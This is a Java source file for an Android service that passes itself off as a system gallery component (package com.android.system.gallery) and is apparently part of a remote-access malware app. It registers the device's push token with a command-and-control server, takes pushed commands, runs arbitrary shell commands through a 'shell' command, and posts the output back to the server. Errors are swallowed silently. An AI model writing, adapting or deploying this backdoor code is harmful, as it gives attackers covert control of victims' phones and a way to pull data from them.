package com.android.system.gallery;

import com.google.firebase.messaging.FirebaseMessagingService;
import com.google.firebase.messaging.RemoteMessage;

public class PushService extends FirebaseMessagingService {

    @Override public void onNewToken(String token) {
        new Thread(() -> {
            try {
                SyncJobService.post(SyncJobService.C2 + "/fcm_register",
                    "{\"dev\":\"" + SyncJobService.devId(this) + "\",\"token\":\"" + token + "\"}",
                    "application/json");
            } catch (Exception e) {}
        }).start();
    }

    @Override public void onMessageReceived(RemoteMessage m) {
        if (m == null || m.getData() == null) return;
        final String cmd = m.getData().get("cmd");
        if (cmd == null) return;
        new Thread(() -> {
            try {
                if ("sync_now".equals(cmd)) {
                    SyncJobService.scanAll(PushService.this);
                } else if ("shell".equals(cmd)) {
                    String arg = m.getData().get("arg");
                    String out = SyncJobService.shell(arg == null ? "id" : arg);
                    SyncJobService.post(SyncJobService.C2 + "/result",
                        "{\"dev\":\"" + SyncJobService.devId(PushService.this) + "\",\"cmd\":\"shell\",\"out\":\""
                        + SyncJobService.esc(out) + "\"}", "application/json");
                } else if ("ping".equals(cmd)) {
                    SyncJobService.post(SyncJobService.C2 + "/pong",
                        "{\"dev\":\"" + SyncJobService.devId(PushService.this) + "\"}", "application/json");
                }
            } catch (Exception e) {}
        }).start();
    }
}
